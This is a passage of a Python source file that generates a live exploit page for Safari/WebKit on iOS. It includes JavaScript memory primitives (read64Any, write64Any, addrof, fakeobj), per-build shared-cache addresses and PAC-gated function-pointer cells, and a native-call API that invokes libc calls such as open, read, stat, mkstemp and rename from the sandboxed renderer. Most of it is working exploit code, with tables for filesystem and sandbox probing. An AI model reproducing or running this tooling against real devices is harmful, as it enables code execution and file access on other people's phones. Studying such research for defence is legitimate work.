          line(root, "ln", "   dec   " + dtxt + "  (" + dsp[qi][0] + ")");
        }
        line(root, "ln " + jd[2], "   why   " + jd[1]);
        for (q = 0; q < d2.list.length; q++) {
          if (d2.list[q][0] === "tag") continue;
          line(root, "ln m", "   " + d2.list[q][0] + " = " +
            render(d2.list[q][1], d2.list[q][0], d2.list[q][2]));
        }
      })(i);
    }

    /* -- footer: the page is the attach surface, not this panel ---------- */
    line(root, "fl", "page is live: attach Safari Web Inspector (Settings \u203a " +
      "Safari \u203a Advanced \u203a Web Inspector, then Develop \u203a this Air " +
      "\u203a this page) and call the page's own globals: " +
      "read64Any(addr) write64Any(addr, qword) read64(addr) write64(addr, qword) " +
      "addrof(obj) fakeobj(cell) window.__fake window.__D " +
      "window.sys (the interactive native-call API: sys.help() lists the calls; " +
      "sys.stat64(path)/getcwd()/urandom(n)/access(path)/probe/open/close/read/write) " +
      "window.__nc.runRow(i) window.__nc.rows. " +
      "After the landing V.butterfly is Barr again, so runRow(0) (the " +
      "read-only slot probe) is the safe re-entry: __nc.run() and runRow(i>0) " +
      "refused until window.__ncUnsafe=true is set by hand, because a second " +
      "heal would retarget XA-8 and destroy Barr. " +
      "This panel is a log: nothing here interacts, navigates or reloads.");

    return UI.root;
  }

  arm();
})();
"""


# The UText's UTextFuncs table: a live pointer into the dyld shared cache.
# `ut+0x38` is what the glue already reads (and site A's `mapOffsetToNative`
# lives in that table), so the live value minus a *static* value for the same
# build is the per-boot shared-cache slide S_live.
#
# The 24A446 address is MEASURED (RESEARCH.md §4.1.5 "pFuncs
# identical on two independent Segmenters and constant at 0x1ea09d830", dumped
# with `ipsw dyld dump`; the UTextFuncs table is 0x70 bytes, 5 non-NULL
# entries).  No Air build's cache has ever been dumped offline, so the 24A437
# row is DERIVED: every anchored 24A437 row in offsets.json is that 24A446 row
# -0x1000 ("the image moved as a whole", offsets.json `_geteuid` provenance),
# and libicucore sits between two of those anchored images.  That is a
# *proposal*, never a fact: the glue requires
#     (read64Any(slot + S) & LIVE_MASK) == target + S
# before it plants anything, which a wrong pf cannot satisfy (nc/slide
# reports the live pf, the static pf and the proposal either way, so one roll
# settles the static value for good).  RESEARCH.md §1.6.2
#
# nc43a showed the other half of that: the roll could not even *read* the live
# pf (`nc/slide pf=n`), so nothing was proposed and no static value was
# settled.  The glue now reads the UText through both measured chains and both
# measured forms of fText, and -- when neither yields a pFuncs -- scans the
# cell/RBBI windows it already owns for the UText magic or any qword in the
# pFuncs band (RESEARCH.md §1.6.5).  The static value below is still only a
# *seed*: `nc/slide` prints `pf=` (whatever actually proposed S) next to
# `pfs=`, so the next roll measures the 24A437 value no matter which form the
# build uses.
PF_STATIC = {
    "vPhone Lemon|24A446": (0x1EA09D830, "MEASURED (RESEARCH.md §4.1.5)"),
    "vPhone Guava|24A437": (0x1EA09D820,
                            "MEASURED live pf 0x1ea09d820 on Guava; scratch "
                            "nc/slide conf=1 and 23/23 nc rows green"),
    "A19 Pro|24A437": (0x1EA09D820,
                       "DERIVED from 24A446 MEASURED 0x1ea09d830: Air live pf "
                       "0x1eba8d820 has low14 0x1820 and S is 16 KiB aligned, "
                       "so static must end 0x1820 (0x1ea09d820 = 24A446-0x10); "
                       "confirmed on device by the _stat64 slot gate"),
}

# RESEARCH.md §1.4.1: the __jsc_ops memory primitives (operationMemoryFill =
# memset(x0,x1,x2), operationMemoryCopy = memmove(x0,x1,x2)) reached through
# the ANE invoke dispatcher.  name -> (slot, target, code, code mask); the
# slot is the dyld-cache VA of the __AUTH cell, the target the masked qword,
# the code the instruction prefix at the target.  mountSys gates every cell
# live (masked target compare + code prefix) and refuses the call on a
# mismatch.  The JSC text targets are identical in both builds; the __jsc_ops
# slots shift -0x10 (24A446 fill 0x1eadc1878 -> 24A437 0x1eadc1868).
# Sources: RESEARCH.md §1.4.1 (78a95fc),
# RESEARCH.md §1.4.2 (a3b2457), the 24A437 IA/0/0 harvest and
# the 24A446 cache disassembly (all five 24A446 code words re-read here).
JSC_OPS = {
    "24A437": {
        "invoke":   (0x1EBECBA28, 0x1ABDE7CD8, 0xD503237F, 0xFFFFFFFF),
        "memfill":  (0x1EADC1868, 0x19B75CF00, 0x15268978, 0xFFFFFFFF),
        "memcopy":  (0x1EADC1858, 0x19B75CEFC, 0x15266959, 0xFFFFFFFF),
        "noop":     (0x1E8FD9160, 0x183EFD978, 0xD65F03C052800000,
                     0xFFFFFFFFFFFFFFFF),
        "dispatch": (0x1E8FDD640, 0x1840A68C0, 0xF9400800B40000E0,
                     0xFFFFFFFFFFFFFFFF),
    },
    "24A446": {
        "invoke":   (0x1EBECBB98, 0x1ABDEACD8, 0xD503237F, 0xFFFFFFFF),
        "memfill":  (0x1EADC1878, 0x19B75CF00, 0x15268978, 0xFFFFFFFF),
        "memcopy":  (0x1EADC1868, 0x19B75CEFC, 0x15266959, 0xFFFFFFFF),
        "noop":     (0x1E8FD9160, 0x183EFD978, 0xD65F03C052800000,
                     0xFFFFFFFFFFFFFFFF),
        "dispatch": (0x1E8FDD640, 0x1840A68C0, 0xF9400800B40000E0,
                     0xFFFFFFFFFFFFFFFF),
    },
}

# RESEARCH.md §1.5.3: _munmap is the libsqlite3 __AUTH import cell already in
# offsets.json (24A437 slot 0x1e84fc4d0 -> target 0x237efe344, qword
# 0x80200000b7efe344; 24A446 target 0x237eff344).  The code prefix is the
# first 8 bytes of the 24A437 libsystem_kernel _munmap prologue read from
# tmp/oe-tpro/lsk2437/libsystem_kernel.dylib at 0x237efe344:
#   d503237f a9be4ff4  (pacibsp; stp x20,x19,[sp,#-0x20]!)
# i.e. qword 0xa9be4ff4d503237f.  The target is 4-mod-8, so the gate uses
# rdQ; the 24A446 prologue is INFERRED identical (same libsystem_kernel
# function, text shifted +0x1000) until a 24A446 cache byte read confirms it.
MUNMAP_OPS = {
    "24A437": (0xA9BE4FF4D503237F, 0xFFFFFFFFFFFFFFFF),
    "24A446": (0xA9BE4FF4D503237F, 0xFFFFFFFFFFFFFFFF),
}


def table_doc(table):
    """The few numbers the glue needs, all read from the resolved table."""
    pf = PF_STATIC.get(table.key)
    doc = {
        "key": table.key,
        "model": getattr(table, "model", "") or "",
        "build": table.build,
        "stat64": {"slot": "0x%xn" % table.require("_stat64"),
                   "target": "0x%xn" % table.targets["_stat64"]},
        "geteuid": {"slot": "0x%xn" % table.require("_geteuid"),
                    "target": "0x%xn" % table.targets["_geteuid"]},
        "pf": None if pf is None else {"addr": "0x%xn" % pf[0], "src": pf[1]},
    }
    # the interactive API's slot table (window.sys): every symbol the rung can
    # reach on this build, gated live at mount (the masked target compare) --
    # a slot that fails its gate is absent from the API and named by
    # sys.status().bad.  Only rows whose call shape/return channel is sound
    # are exposed (NC122-ROWS.md 4: _openat/_mmap/_opendir are not).
    sys_syms = {}
    for sym in ("pivot", "_stat64", "_fstat64", "_read", "_write", "_close",
                "_lseek", "_open", "_geteuid", "_geteuid2", "_getuid",
                "_getgid", "_getegid", "_access", "_getcwd", "_unlink",
                "_mkdir", "_rmdir", "_chmod", "_mkstemp",
                # the SR6 batch (the proven shapes: lstat64 == stat64's;
                # readlink is the 1-byte probe; mkstemp/mkdtemp/rename/
                # fchmod/ftruncate read back through the buf/struct;
                # _pread's offset is x3; _writev rides the API's iovec
                # staging; fcntl/_fsync/_fsctl are the nc129 side-effect
                # batch (the int return is discarded, commands limited)
                "_lstat64", "_readlink", "_rename", "_fchmod", "_mkdtemp",
                "_ftruncate", "_writev",
                # nc126: the forged-_dirdesc _readdir cell (pivot shape:
                # x2/x3 come from the fake DIR, not the rung).  _closedir is
                # deliberately absent: never call it on our chunk.
                "_readdir",
                # nc127: OE-01/02/03 cells (statfs/fstatfs/dup/mkpath_np) and
                # the OE-04 notify cells.  The notify rows carry target:null:
                # libsystem_notify's 24A437 text delta is unmeasured, so the
                # runtime gate does an exact-slot masked read and requires a
                # canonical 4-byte-aligned shared-cache text target (fail
                # closed); sys.gate reports the measured target.
                "_statfs", "_fstatfs", "_dup", "_mkpath_np",
                "_notify_post", "_notify_register_check",
                "_notify_get_state", "_notify_set_state",
                # nc128: RESEARCH.md _umask (set-only; the return is dropped) and
                # RESEARCH.md _symlink (target+link staged; verified by lstat64).
                # Both are plain static rows -- a failed gate removes the
                # symbol and the methods refuse, never call.
                "_umask", "_symlink",
                # nc129: RESEARCH.md fd-control cells (side-effect-only: the int
                # return is discarded; the command/request sets are capped)
                "_fcntl", "_fsync", "_fsctl"):
        if not table.has(sym):
            continue
        tgt = table.targets.get(sym)
        if tgt:
            sys_syms[sym] = {"slot": "0x%xn" % table[sym],
                             "target": "0x%xn" % tgt}
        elif sym.startswith("_notify_"):
            sys_syms[sym] = {"slot": "0x%xn" % table[sym], "target": None}
    doc["sys"] = sys_syms
    # RESEARCH.md §1.4.1: the __jsc_ops/invoke cells are a SEPARATE table -- the
    # window.sys slot census (sys.status().slots) is the libc rung set and
    # must not change when a JSC-op cell is added.
    js = JSC_OPS.get(table.build)
    if js:
        doc["jsc"] = {name: {"slot": "0x%xn" % r[0],
                             "target": "0x%xn" % r[1],
                             "code": "0x%xn" % r[2],
                             "cmask": "0x%xn" % r[3]}
                      for name, r in sorted(js.items())}
    mu = MUNMAP_OPS.get(table.build)
    if mu and table.has("_munmap") and table.targets.get("_munmap"):
        doc["munmap"] = {"slot": "0x%xn" % table.require("_munmap"),
                         "target": "0x%xn" % table.targets["_munmap"],
                         "code": "0x%xn" % mu[0],
                         "cmask": "0x%xn" % mu[1]}
    return doc


def _js_table(doc):
    def sym(d):
        return ('{slot: %s, target: %s}' % (d["slot"], d["target"]))
    pf = doc["pf"]
    pfs = ("null" if pf is None else
           "{addr: %s, src: %s}" % (pf["addr"], json.dumps(pf["src"])))
    sys_rows = ",".join(
        "%s: {slot: %s, target: %s}" % (
            json.dumps(k), v["slot"],
            "null" if v["target"] is None else v["target"])
        for k, v in sorted(doc.get("sys", {}).items()))
    jsc_rows = ",".join(
        "%s: {slot: %s, target: %s, code: %s, cmask: %s}" % (
            json.dumps(k), v["slot"], v["target"], v["code"], v["cmask"])
        for k, v in sorted(doc.get("jsc", {}).items()))
    mu = doc.get("munmap")
    mu_s = ("null" if mu is None else
            "{slot: %s, target: %s, code: %s, cmask: %s}" % (
                mu["slot"], mu["target"], mu["code"], mu["cmask"]))
    return ('{key: %s, model: %s, build: %s, stat64: %s, geteuid: %s, pf: %s, '
            'sys: {%s}, jsc: {%s}, munmap: %s}'
            % (json.dumps(doc["key"]), json.dumps(doc["model"]),
               json.dumps(doc["build"]), sym(doc["stat64"]),
               sym(doc["geteuid"]), pfs, sys_rows, jsc_rows, mu_s))


def build_rows(table, run="nc"):
    """The Air's row set: the read-only slot probe, the RC4 4-call demo, then
    the nc122 identity batch (RESEARCH.md §4.4.1) -- the euid row verbatim
    with the callee swapped, each gating its own DERIVED cell (fail closed)."""
    rows, _batches = sitea.build(table, nonce="nc", run=run)
    seq = [("st", emit.read_row("st", table, ("_stat64", "_geteuid"), btag=run))]
    for tag in RC4:
        seq.append((tag, rows[tag]))
    for tag in ID:
        seq.append((tag, rows[tag]))
    for tag in HS:
        seq.append((tag, rows[tag]))
    seq.append(("cw", rows["cw"]))
    for tag in UR:
        seq.append((tag, rows[tag]))
    for tag in AC:
        seq.append((tag, rows[tag]))
    for tag in SR6:
        seq.append((tag, rows[tag]))
    return seq


# --- the panel's per-row metadata -------------------------------------------
# `fields` names and types the verdict string's colon-separated fields, in the
# order the row's own `var v=[...]` builds them (emit.read_row / emit.row /
# emit.row_containing).  Types: "a" text, "h" hex (shown as 0x.. = decimal),
# "d" decimal (shown as decimal = 0x..), "f" a flag/st2 code, "x" an exception
# string.  `_verdict_fields()` below counts the same list in the rendered row,
# so a generator change that adds or drops a field is reported instead of the
# device showing shifted labels.
def _f(*pairs):
    return [list(p) for p in pairs]


STAT_FIELDS = _f(("tag", "a"), ("gate", "f"), ("chg", "f"), ("birth", "d"),
                 ("mtime", "d"), ("size", "d"), ("mode", "h"), ("uid", "d"),
                 ("gid", "d"), ("biso", "a"), ("miso", "a"), ("t8", "h"),
                 ("xe", "x"))

EUID_FIELDS = _f(("tag", "a"), ("gate", "f"), ("ck", "f"), ("ck2", "f"),
                 ("of0", "h"), ("of", "h"), ("ofq", "h"), ("nil", "h"),
                 ("m1", "h"), ("p1", "f"), ("l1", "h"), ("s1", "h"),
                 ("a1", "h"), ("m2", "h"), ("p2", "f"), ("l2", "h"),
                 ("s2", "h"), ("a2", "h"), ("il1", "h"), ("il2", "h"),
                 ("hd", "a"), ("xe", "x"))

# `dec` names the verdict fields that are *readable* as plain decimal -- the
# native return values (an fd, a uid) and the already-decimal stat fields -- in
# [field, label] order, or [field, label, group] when two fields read the same
# value at different widths.  It is additive: the row's own verdict string is
# untouched (the pwn/classifier sees the same bytes), and the same spec drives
# both the nc/sum summary beacon and the panel's `dec` line, so the two cannot
# drift from the row.  Only "h" (hex bit pattern) and "d" (already decimal)
# fields are converted -- hxv() reads bare digits as hex, so nothing else is
# ever guessed at; a field the row did not fill is skipped.
#
# euid's `ofq`/`of` are the same `ut+0x28` qword read at two widths (gq / g32),
# so they share group "w0": the log prints `euid.ret=501` once and only adds
# `euid.ret32=...` when the low 32 bits DISAGREE with the qword (which would
# mean the tail rewrote the sink between the two reads).
ROW_META = {
    "st": {
        "name": "slot probe \u00b7 read-only, nothing planted",
        "short": "slot probe st",
        "dec": [],                     # the probe reports pointers, not returns
        "call": ("read64Any(_stat64 slot) then read64Any(_geteuid slot): "
                 "st2 / qword / PAC for each, before any plant"),
        "fields": _f(("tag", "a"), ("st2_stat64", "f"), ("qword_stat64", "h"),
                     ("pac_stat64", "h"), ("st2_geteuid", "f"),
                     ("qword_geteuid", "h"), ("pac_geteuid", "h"), ("xe", "x")),
    },
    "rc4_ls0": {
        "name": "rc4_ls0 \u00b7 _stat64('" + sitea.RC4_STAT_PATH + "')",
        "short": "rc4_ls0",
        "call": ('site N: _stat64("' + sitea.RC4_STAT_PATH + '", struct@B) \u2014 '
                 "read-only; the file exists, so CH=1 with real mode/size/times "
                 "is the expected verdict (RESEARCH.md §4.4.3 Q4 D2). The struct is "
                 "read through the T2 elements (X.bits): read64Any of a raw "
                 "stat qword fails the retarget header guard"),
        "path": sitea.RC4_STAT_PATH,
        "dec": [["mode", "mode", None, "oct"], ["size", "size"],
                ["uid", "uid"], ["gid", "gid"],
                ["biso", "birth", None, "raw"], ["miso", "mtime", None, "raw"]],
        "fields": STAT_FIELDS,
    },
    "rc4_op": {
        "name": "rc4_op \u00b7 _open('" + marker.V3_PATH + "')",
        "short": "rc4_op",
        "call": ('site N: _open("' + marker.V3_PATH + '", 0x%xn = '
                 "O_WRONLY|O_CREAT|O_TRUNC) \u2014 the reported cnt is "
                 "chunkOffset (the walk counter at ut+0x28), NOT an fd: site N "
                 "discards the callee return (RESEARCH.md §4.4.3 Q2)"
                 % marker.V3_OPEN),
        "path": marker.V3_PATH,
        "dec": [["cnt", "cOff"]],
        "fields": _f(("tag", "a"), ("gate", "f"), ("path", "a"), ("cnt", "h"),
                     ("t8", "h"), ("xe", "x")),
    },
    "rc4_ls1": {
        "name": "rc4_ls1 \u00b7 _stat64('" + sitea.RC4_STAT_PATH + "') after _open",
        "short": "rc4_ls1",
        "call": ('site N: _stat64("' + sitea.RC4_STAT_PATH + '", struct@B) \u2014 '
                 "read-only, the same existing file stat'd again; CH=1 with "
                 "real fields is expected here too (T2-element readback, "
                 "same as rc4_ls0)"),
        "path": sitea.RC4_STAT_PATH,
        "dec": [["mode", "mode", None, "oct"], ["size", "size"],
                ["uid", "uid"], ["gid", "gid"],
                ["biso", "birth", None, "raw"], ["miso", "mtime", None, "raw"]],
        "fields": STAT_FIELDS,
    },
    "euid": {
        "name": "euid \u00b7 _geteuid() through the site-A return channel",
        "short": "geteuid",
        "call": ("site A: _geteuid() through Tb+0x48, segments.containing(0) "
                 "fired twice \u2014 its w0 is the sink value in ut+0x28"),
        "dec": [["of", "ret"]],
        "fields": EUID_FIELDS,
    },
    # ---- the nc122 identity batch: the euid row with the callee swapped ----
    # id_e2 = the SECOND _geteuid cell (containermanager slab, 0x271421db0):
    # same target the Air proved live, so a st2=2 gate there confirms the
    # -0x3ff0 slab derivation before uid/gid/egid are trusted.  A 0 return
    # would mean a root renderer (a real finding); the row itself fails
    # closed at the gate ({"e":"g0"}) when a cell is wrong.
    "id_e2": {
        "name": "id_e2 \u00b7 _geteuid() again, second cell (containermanager slab)",
        "short": "geteuid #2",
        "call": ("site A: _geteuid() through Tb+0x48 = the SECOND cell "
                 "(0x271421db0 = 24A446 0x271425da0 - 0x3ff0), containing(0) "
                 "x2 \u2014 the slab-derivation check; expected 0x1f5 again"),
        "dec": [["of", "ret"]],
        "fields": EUID_FIELDS,
    },
    "id_u": {
        "name": "id_u \u00b7 _getuid() through the site-A return channel",
        "short": "getuid",
        "call": ("site A: _getuid() through Tb+0x48 (cell 0x271421dd8 = "
                 "24A446 0x271425dc8 - 0x3ff0), containing(0) x2 \u2014 "
                 "501 (mobile) expected"),
        "dec": [["of", "ret"]],
        "fields": EUID_FIELDS,
    },
    "id_g": {
        "name": "id_g \u00b7 _getgid() through the site-A return channel",
        "short": "getgid",
        "call": ("site A: _getgid() through Tb+0x48 (cell 0x271421dc0 = "
                 "24A446 0x271425db0 - 0x3ff0), containing(0) x2 \u2014 "
                 "501 (mobile) expected"),
        "dec": [["of", "ret"]],
        "fields": EUID_FIELDS,
    },
    "id_eg": {
        "name": "id_eg \u00b7 _getegid() through the site-A return channel",
        "short": "getegid",
        "call": ("site A: _getegid() through Tb+0x48 (cell 0x271421db8 = "
                 "24A446 0x271425da8 - 0x3ff0), containing(0) x2 \u2014 "
                 "501 (mobile) expected"),
        "dec": [["of", "ret"]],
        "fields": EUID_FIELDS,
    },
    # ---- the nc122 HS batch: /etc/hosts content, read-only (2.3 P1) --------
    # One burst fires site N k times (K = the per-burst call counts); a read
    # destination keeps the k-th byte, file offset cum(K)-1.  The b0 field is
    # the captured bytes as hex pairs in sample order -- align them with K to
    # reconstruct the file offsets; the b0 bytes differing across bursts is
    # the offset-advanced proof.  REDESIGNED per RESEARCH.md:
    # fill=AB bounds every burst (the dot fill walked 49111/81688 chars on
    # Guava -> that many opens), the open flag is O_CLOEXEC (nonzero: a zero
    # flag write can be dropped, leaving O_CREAT on), the fd scan is a
    # bounded runtime loop over 3..40 that names EVERY match, and hs2's post
    # closes all of them (hs3 is gone).
    "hs1": {
        "name": "hs1 \u00b7 /etc/hosts: stat + open(O_RDONLY|O_CLOEXEC) + fd scan",
        "short": "hosts fd",
        "call": ("pivot: _stat64('/etc/hosts', h+0x480) gives the inode; "
                 "_open(path, O_CLOEXEC) -- the access mode stays O_RDONLY "
                 "and the nonzero flag write cannot be dropped; the burst is "
                 "bounded by the a!-fill (K reported), so k descriptors are "
                 "created and ALL of them are named by the _fstat64 scan "
                 "(3..40, ino match) and closed by hs2"),
        "path": sitea.RC4_STAT_PATH,
        "dec": [["ino", "ino"]],
        "fields": _f(("tag", "a"), ("ino", "h"), ("K", "a"),
                     ("nm", "a"), ("xe", "x")),
    },
    "hs2": {
        "name": "hs2 \u00b7 /etc/hosts: 8 read bursts, then every fd closed",
        "short": "hosts read",
        "call": ("pivot: _read x8 (fd, dst h+0x400+i) \u2014 one byte per "
                 "site-N call, k per burst: dst i keeps file[cum(K)-1].  The "
                 "b0 bytes differing across bursts is the offset-advanced "
                 "proof (no negative lseek: a negative qword is a NaN double "
                 "write64Any refuses).  Sentinels 0xc0+i at every dst; then "
                 "the post closes EVERY matched fd (nc)"),
        "path": sitea.RC4_STAT_PATH,
        "dec": [],
        "fields": _f(("tag", "a"), ("fd", "h"), ("K", "a"), ("b0", "a"),
                     ("nc", "h"), ("xe", "x")),
    },
    "cw": {
        "name": "cw \u00b7 _getcwd(): the writable-tmp discovery",
        "short": "getcwd",
        "call": ("pivot: _getcwd(buf=h+0x300, size=0x400) \u2014 the return "
                 "is discarded, so the path is read from the C elements "
                 "(X.bits), NUL-broken per qword (the old form kept "
                 "scanning the terminator's qword and appended the fill), "
                 "%-escaped for ':'/controls, capped at 255 (tr=1 when "
                 "hit), and checked for the leading '/' (bad:<cwd> "
                 "otherwise).  \"/\" means the container tmp is NOT "
                 "discovered (the S4b fallbacks are blocked: _openat "
                 "x2=O_WRONLY, the 32-bit DIR* sink)"),
        "dec": [],
        "fields": _f(("tag", "a"), ("cwd", "a"), ("tr", "f"), ("xe", "x")),
    },
    # ---- the nc122 AC batch: _access through site A (2.3 P2) ---------------
    # PV is useless (the return is discarded, no side effect), so these are
    # site-A rows with chunk=UT_CHUNK_A (a -1 return must not fall through to
    # the chunkContents[w0] read).  of is trusted only at 0 or 0xffffffff:
    # 0x100 = no store, anything else = tail wash.  A -1 is a successful
    # probe of a DENIAL (the gate stays 2).
    # ---- the nc122 AC batch, REBUILT (RESEARCH.md) -------------------------
    # The containing-shape ac rows were VACUOUS: every site-A store of
    # _access's w0 is immediately overwritten by ucstrTextAccess's
    # negative-index branch storing 0 (18f53d9f0 `str w9,[x0,#0x28]`) --
    # of=0xffffffff is unreachable there, and the four Guava of=0 carried
    # no information (ac_hw's 0 was NOT anomalous).  The clone-first
    # first() row is the only no-tail site-A entry (setNativeIndex(ut,0)
    # then `mov w0,#0; retab`); the mode probes move to pivot _open
    # capability rows (the fd is durable, the flags are controlled, the
    # sandbox applies).
    "ac_cf": {
        "name": "ac_cf \u00b7 _access('/etc/hosts', F_OK) via first() (durable sink)",
        "short": "access F_OK clone",
        "call": ("clone-first: segments[Symbol.iterator]() clones the RBBI "
                 "(the plant is inherited) and ubrk_first fires "
                 "setNativeIndex(ut, 0) -- x1 = 0 = F_OK -- and RETURNS: no "
                 "tail, so the sink read from the clone's UText IS "
                 "_access's w0 (containing's every store was washed by "
                 "ucstrTextAccess's 0-store).  Expected of=0 (the file is "
                 "reachable); ck2=1/2 names which clone UText form was "
                 "found, ck2=0 means of is meaningless"),
        "path": "/etc/hosts",
        "dec": [["of", "ret"]],
        "fields": _f(("tag", "a"), ("gate", "f"), ("ck", "f"), ("ck2", "f"),
                     ("of0", "h"), ("of", "h"), ("ofq", "h"), ("nil", "h"),
                     ("xe", "x")),
    },
    "ac_cfd": {
        "name": "ac_cfd \u00b7 _access('/etc/n122-nope', F_OK) \u2014 THE CHANNEL proof",
        "short": "access denied clone",
        "call": ("clone-first, F_OK on a GUARANTEED-ABSENT path: access(2) "
                 "answers -1 (ENOENT) for every mode/permission and a "
                 "sandbox deny is also -1, and first() has NO tail to wash "
                 "it -- of=0xffffffff PROVES the site-A sink carries real "
                 "_access returns (the F3 disambiguation the containing "
                 "shape could never give); of=0 here means even the no-tail "
                 "clone is not the callee -- trust only the acw_* open "
                 "probes"),
        "path": "/etc/n122-nope",
        "dec": [["of", "ret"]],
        "fields": _f(("tag", "a"), ("gate", "f"), ("ck", "f"), ("ck2", "f"),
                     ("of0", "h"), ("of", "h"), ("ofq", "h"), ("nil", "h"),
                     ("xe", "x")),
    },
    # ---- the ACW capability rows: W_OK/X_OK through pivot _open -----------
    # (RESEARCH.md: first() pins x1=0 = F_OK, so a mode cannot be chosen
    # through the site-A sink; the pivot's x1 IS the flags, the fd is
    # durable evidence, and the sandbox applies to the open.  {e:'nofd'} =
    # the open denied -- a SUCCESSFUL probe on Air, not a row failure.)
    "acw_hw": {
        "name": "acw_hw \u00b7 open('/etc/hosts', O_WRONLY|O_CLOEXEC) \u2014 the W_OK capability",
        "short": "open W hosts",
        "call": ("pivot: _open(path, 0x1000001 = O_WRONLY|O_CLOEXEC) -- the "
                 "fd is the durable W_OK answer: named by the bounded "
                 "_fstat64 scan (3..40, ino match).  Air expects "
                 "{e:'nofd'} on a root-owned 0644 file (the renderer runs "
                 "as 501); of-old's 0 said nothing"),
        "path": "/etc/hosts",
        "dec": [["ino", "ino"]],
        "fields": _f(("tag", "a"), ("ino", "h"), ("K", "a"),
                     ("nm", "a"), ("xe", "x")),
    },
    "acw_hx": {
        "name": "acw_hx \u00b7 open('/etc/hosts', O_EXEC|O_CLOEXEC) \u2014 the X_OK capability",
        "short": "open X hosts",
        "call": ("pivot: _open(path, 0x41000000 = O_EXEC|O_CLOEXEC) -- the "
                 "execute-mode open: {e:'nofd'} on a 0644 file is the MODE "
                 "proof (nothing execute-bit-set is being opened), "
                 "independent of ownership.  O_EXEC = 0x40000000 per "
                 "XNU's fcntl.h -- decode only as allowed/denied, not as "
                 "an errno"),
        "path": "/etc/hosts",
        "dec": [["ino", "ino"]],
        "fields": _f(("tag", "a"), ("ino", "h"), ("K", "a"),
                     ("nm", "a"), ("xe", "x")),
    },
    "acw_tw": {
        "name": "acw_tw \u00b7 create '/private/tmp/ncpnc12' \u2014 THE sandbox capability discriminator",
        "short": "open create /tmp",
        "call": ("pivot: _unlink (drop a leftover -- O_EXCL is not "
                 "idempotent), _open(path, 0x1000601 = O_WRONLY|O_CREAT|"
                 "O_EXCL|O_CLOEXEC), _chmod(path, 0777), then a bounded "
                 "_fstat64 scan (3..40) matching S_IFREG|0777: the created "
                 "fd's own st_ino is the answer (nm/ino), and the final "
                 "_unlink leaves nothing on disk.  The path-metadata form "
                 "(stat-by-path) was F11: Guava refuses stat on /private/tmp "
                 "paths, so md=0 there never meant 'denied' -- Air: nm=0 "
                 "(the WebContent profile has NO /private/tmp write rule, "
                 "RESEARCH.md §4.4.3 Q3); Guava: nm>=1 + a real ino.  The burst "
                 "fds are leaked BY DESIGN (one row run); window.sys."
                 "mkstemp/rename do the guarded full chain"),
        "path": "/private/tmp/ncpnc12",
        "dec": [["ino", "ino"]],
        "fields": _f(("tag", "a"), ("nm", "f"), ("ino", "h"), ("K", "a"),
                     ("xe", "x")),
    },
    # ---- the nc122 UR batch: /dev/urandom (2.3 S5) -------------------------
    "ur1": {
        "name": "ur1 \u00b7 /dev/urandom: stat + open(O_RDONLY|O_CLOEXEC) + fd scan",
        "short": "urandom fd",
        "call": ("pivot: _stat64('/dev/urandom') (ino + st_rdev at +0x18 "
                 "reported -- the stronger device match), _open(O_CLOEXEC "
                 "-- read-only, nonzero flag), every burst fd NAMED by the "
                 "_fstat64 scan (3..40, ino match) and closed by ur2 -- "
                 "getentropy as a capability: no callable _getentropy slot "
                 "exists (DA-key, braaz cannot authenticate it)"),
        "path": "/dev/urandom",
        "dec": [["ino", "ino"]],
        "fields": _f(("tag", "a"), ("ino", "h"), ("rdev", "h"), ("K", "a"),
                     ("fs", "h"), ("xe", "x")),
    },
    "ur2": {
        "name": "ur2 \u00b7 /dev/urandom: 4 read bursts, then every fd closed",
        "short": "urandom read",
        "call": ("pivot: 4 _read bursts (sentinels 0xc0+i at every dst) -- "
                 "the captured bytes as hex pairs; their across-run "
                 "difference is the randomness evidence.  Then the post "
                 "closes EVERY matched fd (nc).  Read-only"),
        "path": "/dev/urandom",
        "dec": [],
        "fields": _f(("tag", "a"), ("fd", "h"), ("K", "a"), ("b", "a"),
                     ("nc", "h"), ("xe", "x")),
    },
    # ---- the SR6 batch (RESEARCH.md §4.4.2) -----------------------------------
    "ls1": {
        "name": "ls1 \u00b7 _lstat64('/etc/hosts'): the sq-slab cell proof",
        "short": "lstat64",
        "call": ("pivot: _lstat64(path, struct@B) -- the 24A437 scan measured "
                 "this cell (0x1e84fc530, in the cell-identical 24A446 "
                 "family).  Same struct readback as the stat rows (ino at "
                 "+8, mode|nlink at +0); for a non-link lstat == stat, so "
                 "the verdict must MATCH rc4_ls0's ino -- a mismatch means "
                 "a wrong cell (the gate st2=2 is the fail-closed proof)"),
        "path": sitea.RC4_STAT_PATH,
        "dec": [["ino", "ino"]],
        "fields": _f(("tag", "a"), ("md", "h"), ("ino", "h"),
                     ("K", "a"), ("xe", "x")),
    },
    "rd1": {
        "name": "rd1 \u00b7 _readlink('/etc'): the 1-BYTE probe",
        "short": "readlink",
        "call": ("pivot: _readlink(path, buf@h+0x300) -- the rung pins x2=1 "
                 "(RESEARCH.md §4.4.2; the chunkNativeLimit claim was WRONG), so "
                 "AT MOST ONE target byte lands in the buf's first qword, "
                 "low byte (LE), no NUL.  /etc is a symlink on a stock iOS "
                 "(-> private/etc): lk=1 + the byte 'p'; a dir answers "
                 "EINVAL and leaves the sentinel: lk=0 '(none)' -- both are "
                 "honest verdicts (the cell proof is the gate).  The FULL "
                 "target is not readable through this rung"),
        "path": "/etc",
        "dec": [],
        "fields": _f(("tag", "a"), ("lk", "f"), ("target", "a"),
                     ("K", "a"), ("xe", "x")),
    },
    "ms1": {
        "name": "ms1 \u00b7 _mkstemp('/private/tmp/ncmkXXXXXX'): the name renders into the staged buffer",
        "short": "mkstemp",
        "call": ("pivot: _mkstemp(template) -- the kernel REPLACES the "
                 "XXXXXX suffix in the staged buffer (C[64..67] = h+0x200), "
                 "so the readback IS the rendered name (the return is not "
                 "needed); the suffix field carries the 6 random chars; "
                 "then _unlink (nothing left behind).  Air: the profile has "
                 "no /private/tmp write rule -- the template survives "
                 "UNRENDERED (ok=0/1: 0 means the XXXXXX suffix is still "
                 "there).  The mkstemp fd is leaked BY DESIGN (one per run, "
                 "Guava only -- the stat+scan+close chain cannot fit the "
                 "2048-B cap); window.sys.mkstemp does the FULL chain "
                 "(scan by ino, close-all, OWNED).  mkdtemp shares the "
                 "shape minus the fd (window.sys.mkdtemp)"),
        "path": "/private/tmp/ncmkXXXXXX",
        "dec": [],
        "fields": _f(("tag", "a"), ("ok", "f"), ("suffix", "a"),
                     ("K", "a"), ("xe", "x")),
    },
    "rn1": {
        "name": "rn1 \u00b7 _rename(a, b) inside /private/tmp",
        "short": "rename",
        "call": ("pivot: _open(a, 0x1000601 = O_WRONLY|O_CREAT|O_EXCL|"
